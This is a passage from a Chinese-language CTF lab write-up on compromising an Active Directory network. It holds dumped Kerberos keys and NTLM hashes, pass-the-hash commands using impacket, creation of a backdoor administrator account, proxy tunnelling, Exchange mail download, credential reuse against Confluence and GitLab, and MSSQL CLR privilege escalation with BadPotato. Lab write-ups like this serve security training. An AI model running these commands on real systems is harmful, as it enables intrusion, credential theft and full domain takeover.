pen.me\userd:aes128-cts-hmac-sha1-96:fc0ffc27c1ab4185739f9e18dbfd6383
pen.me\userd:des-cbc-md5:a45726a79ba8bc2f
pen.me\exchange:aes256-cts-hmac-sha1-96:f265e64d7428db55e4d423ec80776c2bc05476696db7a730b223e8e768b8ee25
pen.me\exchange:aes128-cts-hmac-sha1-96:9d27741e522e2050487c1a224ab56b53
pen.me\exchange:des-cbc-md5:51f4d9a820f46129
fffffilm:aes256-cts-hmac-sha1-96:208bfc0694a21d9f0752fd4b13e1ecf38bd3ffc66ab78a3232532eb8850253e1
fffffilm:aes128-cts-hmac-sha1-96:ed064bfdaf80cca077601cd3a02c5ebd
fffffilm:des-cbc-md5:1c6e403725250870
DCADMIN$:aes256-cts-hmac-sha1-96:49ed032bcd0d0cb051383f3231a62695593353d0506d000f54a8461550e8500f
DCADMIN$:aes128-cts-hmac-sha1-96:162e2fd3510b3dadf1d9eef7e5fa36b1
DCADMIN$:des-cbc-md5:13510dbf68c4d9a1
IZ1TUCEKFDPCEMZ$:aes256-cts-hmac-sha1-96:b7e7afe1327642325f73025556470321682e7660aa59b343d17040c8a2a62d51
IZ1TUCEKFDPCEMZ$:aes128-cts-hmac-sha1-96:5369e79b412a8e5b9e5250f8f5ff3bd1
IZ1TUCEKFDPCEMZ$:des-cbc-md5:2c254315c123da49
IZ88QYK8Y8Y3VXZ$:aes256-cts-hmac-sha1-96:cdd1740f4a5b6376677cf34935913abf0e7820dfbc24393975b8ad1076919231
IZ88QYK8Y8Y3VXZ$:aes128-cts-hmac-sha1-96:7ab68d2dec5662589f0aab22c1655e28
IZ88QYK8Y8Y3VXZ$:des-cbc-md5:d0c1c7d652d6c137
PENTEST$:aes256-cts-hmac-sha1-96:9e88acd10fce2745df86e929cf8edf006986f871208880edc943a7c1cce6a1ae
PENTEST$:aes128-cts-hmac-sha1-96:ef68bb49005b87919219232cb235192f
PENTEST$:des-cbc-md5:68e3706e9867b91a
```

![image-20250524155914479](./images/21.webp)

记下这两个哈希

```
pen.me\Administrator:500:aad3b435b51404eeaad3b435b51404ee:0f91138ef5392b87416ed41cb6e810b7:::
pen.me\exchange:1148:aad3b435b51404eeaad3b435b51404ee:21a43bd74a20a330ef77a4e7bd179d8c:::
```

然后利用PTH先加一个管理员用户

```bash
proxychains -q impacket-smbexec  -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected] -codec gbk
```

然后

```cmd
net user fffffilm Password@973 /add
net localgroup administrators fffffilm /add
```

rdp上去扫内网

```cmd
172.25.12.7:445 open
172.25.12.7:139 open
172.25.12.7:135 open
172.25.12.7:88 open
[*] OsInfo 172.25.12.7    (Windows Server 2016 Standard 14393)
[*] NetInfo
[*]172.25.12.7
   [->]DCadmin
   [->]172.25.12.7
   [->]172.24.7.5
172.25.12.19:808 open
172.25.12.9:88 open
172.25.12.7:88 open
172.25.12.9:445 open
172.25.12.19:445 open
172.25.12.29:445 open
172.25.12.7:445 open
172.25.12.19:443 open
172.25.12.9:139 open
172.25.12.19:139 open
172.25.12.29:139 open
172.25.12.9:135 open
172.25.12.7:139 open
172.25.12.19:135 open
172.25.12.29:135 open
172.25.12.7:135 open
172.25.12.19:81 open
172.25.12.9:80 open
172.25.12.19:80 open
172.25.12.19:8172 open
[*] OsInfo 172.25.12.7    (Windows Server 2016 Standard 14393)
[*] NetInfo
[*]172.25.12.19
   [->]IZ1TUCEKFDPCEMZ
   [->]172.25.12.19
[*] NetInfo
[*]172.25.12.29
   [->]IZ88QYK8Y8Y3VXZ
   [->]172.25.12.29
[*] NetInfo
[*]172.25.12.9
   [->]DC
   [->]172.25.12.9
   [->]172.24.7.3
[*] NetBios 172.25.12.29    PEN\IZ88QYK8Y8Y3VXZ
[*] NetInfo
[*]172.25.12.7
   [->]DCadmin
   [->]172.25.12.7
   [->]172.24.7.5
[*] NetBios 172.25.12.9     [+] DC:DC.pentest.me                 Windows Server 2016 Standard 14393
[*] NetBios 172.25.12.19    IZ1TUCEKFDPCEMZ.pen.me              Windows Server 2016 Datacenter 14393
[*] OsInfo 172.25.12.9    (Windows Server 2016 Standard 14393)
[*] WebTitle http://172.25.12.19:81    code:403 len:1157   title:403 - 禁止访问: 访问被拒绝。
[*] WebTitle http://172.25.12.9        code:200 len:703    title:IIS Windows Server
[+] PocScan http://172.25.12.9 poc-yaml-active-directory-certsrv-detect
[*] WebTitle https://172.25.12.19:8172 code:404 len:0      title:None
[*] WebTitle http://172.25.12.19       code:403 len:0      title:None
[*] WebTitle https://172.25.12.19      code:302 len:0      title:None 跳转url: https://172.25.12.19/owa/
[*] WebTitle https://172.25.12.19/owa/auth/logon.aspx?url=https%3a%2f%2f172.25.12.19%2fowa%2f&reason=0 code:200 len:28242  title:Outlook
```

做代理

> listen 9999
> agent -rhost 172.24.7.16 -rport 9999

![image-20250524161103450](./images/22.webp)

拿到哈希继续PTH

```bash
proxychains python wmiexec.py pen.me/[email protected] -hashes :0f91138ef5392b87416ed41cb6e810b7 -codec gbk

proxychains impacket-smbexec -hashes :0f91138ef5392b87416ed41cb6e810b7 pen.me/[email protected] -codec gbk
```

![image-20250524181040660](./images/23.webp)

flag{Group_Policy!s}

### flag10（172.25.12.19

继续PTH，19这台机子总起不来不知道为什么（第一次起来了，但没打到PTH这里，后面又开了几次都没起来，实在舍不得沙砾了就不打了了，反正也就一个PTH读flag，然后rdp上去拿邮件再拿flag就行了。

```bash
proxychains impacket-smbexec -hashes :0f91138ef5392b87416ed41cb6e810b7 pen.me/[email protected] -codec gbk
```

flag{Dc_Administrator_can_do_anything!}

### flag11（172.25.12.19

看邮件就好了，用exchange用户看邮件就行

```bash
proxychains -q python pthexchange.py --target http://172.25.12.19/ --username exchange --password '00000000000000000000000000000000:21a43bd74a20a330ef77a4e7bd179d8c' --action Download
```

flag{Exchange_have_so_many_things}

### flag12（172.26.8.16

172.24.7.23上有个Confluence，使用这个登录成功:`usera:Admin3gv83`

![image-20250526115746559](./images/24.webp)

可以拿到一个execl表

![image-20250526115739832](./images/25.webp)

172.24.7.23上有个gitlab，并且存在账号复用

```bash
echo 'grant_type=password&username=usera&password=Admin3gv83' > auth.txt
proxychains -q curl --data "@auth.txt" --request POST http://172.24.7.23/oauth/token
```

得到

```json
{"access_token":"a40510f126e0e767a4fe1062e1d5fbae84d8a0c335da8f2fe3f8b3f1af86cf23","token_type":"Bearer","expires_in":7200,"refresh_token":"8ad4a95ff4e5704a9eb567ee4a7255fea3c1000af30501b3eed676f1394539fd","scope":"api","created_at":1748079786}
```

再执行

```bash
proxychains -q curl --header "Authorization: Bearer a40510f126e0e767a4fe1062e1d5fbae84d8a0c335da8f2fe3f8b3f1af86cf23" http://172.24.7.23/api/v4/users | jq
```

![image-20250524174505859](./images/26.webp)

可以知道一共只有三个有效用户，luzizhuo、usera和root，用luzizhuo登录进入gitlab，有一个私人项目叫 Financial system-demo，找到commit记录信息：

```
IP: 172.26.8.16
username: sa
password: sqlserver_2022
```

利用smbclient上传文件

```bash
proxychains python3 smbclient.py -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected]

# shares
ADMIN$
C$
IPC$
# use C$
# pwd
/
# put fscan.exe
# put agent.exe
# ls
......
-rw-rw-rw-    3299328  Sat May 24 17:37:58 2025 agent.exe
-rw-rw-rw-    6427136  Sat May 24 17:36:03 2025 fscan.exe
```

然后用之前拿的哈希PTH上去执行命令

```bash
proxychains -q impacket-smbexec  -hashes :5d0f79eaf7a6c0ad70bcfce6522d2da1 pentest.me/[email protected] -codec gbk
```

扫描得到

```cmd
(icmp) Target 172.26.8.12     is alive
(icmp) Target 172.26.8.16     is alive
[*] Icmp alive hosts len is: 2
172.26.8.16:445 open
172.26.8.12:445 open
172.26.8.16:139 open
172.26.8.16:135 open
172.26.8.16:1433 open
172.26.8.12:139 open
172.26.8.12:135 open
[*] alive ports len is: 7
start vulscan
[*] NetInfo
[*]172.26.8.12
   [->]IZMN9U6ZO3VTRPZ
   [->]172.24.7.43
   [->]172.26.8.12
[*] NetInfo
[*]172.26.8.16
   [->]iZq7i1huitnk6hZ
   [->]172.26.8.16
[*] NetBios 172.26.8.16     WORKGROUP\iZq7i1huitnk6hZ           Windows Server 2016 Datacenter 14393
```

目标是172.26.8.16，并且开了1433端口。

搭一下代理，最后的代理状态如下：

> listen 9999
> agent -rhost 172.24.7.16 -rport 9999

![image-20250524180209380](./images/27.webp)

用[Ridter/PySQLTools: Mssql利用工具](https://github.com/Ridter/PySQLTools)一把梭提权拿下了。

```bash
proxychains -q python PySQLTools.py sa:'sqlserver_2022'@172.26.8.16 -debug
```

![image-20250524175556251](./images/28.webp)

```
enable_ole
enable_clr
```

![image-20250524175119394](./images/29.webp)

```
install_clr
clr_badpotato whoami
```

![image-20250524175218995](./images/30.webp)

```bash
clr_badpotato type C:\Users\Administrator\Desktop\flag.txt
```

![image-20250524175322215](./images/31.webp)

flag{clr?no_flag}
